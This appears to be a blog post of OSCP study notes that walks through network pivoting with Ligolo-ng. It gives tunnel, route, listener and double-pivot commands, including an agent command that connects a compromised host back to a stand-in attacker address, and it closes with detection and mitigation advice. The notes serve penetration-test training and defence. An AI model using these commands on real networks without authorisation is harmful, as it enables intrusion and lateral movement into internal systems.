---
lang: en
title: "Pivoting with Ligolo-ng, step by step"
date: 2026-12-27 09:00:00 +0100
categories: [OSCP Notes, Pivoting]
tags: [oscp, pivoting, ligolo-ng, networking]
description: "Reach an internal network through a compromised host: the tunnel, the routes, the return path and the usual traps."
---

## When to use this

You can run a program on a host that has access to a network you cannot reach. Ligolo-ng gives your machine a network interface into it, so your tools work without `proxychains`.

Two roles to keep apart: the **proxy** runs on your machine and has the console; the **agent** runs on the pivot, needs no administrator rights, and connects back to you.

## Quick commands

**1. On your machine**, create the interface and start the proxy:

```bash
sudo ip tuntap add user $(whoami) mode tun ligolo
sudo ip link set ligolo up
sudo ligolo-proxy -selfcert -laddr 0.0.0.0:11601
```

**2. On the pivot**, start the agent:

```bash
./agent -connect <ATTACKER_IP>:11601 -ignore-cert
```

**3. In the proxy console**, choose the session, read the networks of the pivot and start the tunnel:

```text
session
ifconfig
start
```

**4. In a normal terminal on your machine**, add the route to the network *behind* the pivot:

```bash
ip route get <PIVOT_IP>
sudo ip route add 10.1.2.0/24 dev ligolo
ip route show dev ligolo
nmap -sT -Pn 10.1.2.15
```

## How it works

The interface receives IP packets from your machine. The proxy sends them through the TLS connection, and the agent opens ordinary connections on the internal network. Because the agent connects out to you, inbound filtering on the pivot does not matter.

Since the agent opens real connections, a SYN scan brings nothing here: use `-sT`, and `-Pn` to avoid misleading ping results.

### Reach the pivot's own localhost

A service listening on `127.0.0.1` of the pivot has no address in the internal network. Ligolo-ng reserves `240.0.0.1` for it:

```bash
sudo ip route add 240.0.0.1/32 dev ligolo
curl http://240.0.0.1:8080
```

### Let an internal machine reach you

An internal host often cannot connect to your machine, only to the pivot. A listener opens a port **on the pivot** and forwards it to your machine:

```text
listener_add --addr 0.0.0.0:30000 --to 127.0.0.1:10000 --tcp
listener_list
```

The internal host then connects to the pivot's address on port 30000, and you receive it on port 10000. The same listener can serve a file over HTTP.

### A second pivot

From the session on pivot A, forward the proxy port, then connect the agent of host B to A:

```text
listener_add --addr 0.0.0.0:11601 --to 127.0.0.1:11601 --tcp
```

```bash
./agent -connect <PIVOT_A_IP>:11601 -ignore-cert
sudo ip tuntap add user $(whoami) mode tun ligolo2
sudo ip link set ligolo2 up
sudo ip route add 10.1.3.0/24 dev ligolo2
```

In the console, choose the session of B and start it on the second interface with `start --tun ligolo2`.

## Common mistakes

- **Routing the network you already use to reach the pivot.** The connection cuts itself. Check with `ip route get` first; to recover, delete the route.
- **Adding the route and forgetting `start`.**
- **Sending a connection from an internal host to your own address.** It must target the pivot and the port of the listener.
- **A web service that answers 400 or 403.** It may check the `Host` header: send `Host: localhost`, or use an SSH local forward.

## Clean up

```bash
sudo ip route del 10.1.2.0/24 dev ligolo
sudo ip link delete ligolo
```

Remove the agent from the pivot as well, and note its location and the time in the report.

## Detection and mitigation

- `-ignore-cert` accepts any certificate. On a real engagement, use `-accept-fingerprint` so that the agent talks only to your proxy.
- Filter outbound traffic: a server rarely needs to open connections to unknown addresses, even on port 443.
- Look for long-lived TLS sessions with a self-signed certificate, and for one server suddenly connecting to many internal hosts.
- Segment: a machine with two network cards is a bridge between two zones, and should be treated as such.

## References

- [Ligolo-ng](https://github.com/nicocha30/ligolo-ng) and its [documentation](https://docs.ligolo.ng/)
- [MITRE ATT&CK T1572: Protocol Tunneling](https://attack.mitre.org/techniques/T1572/)
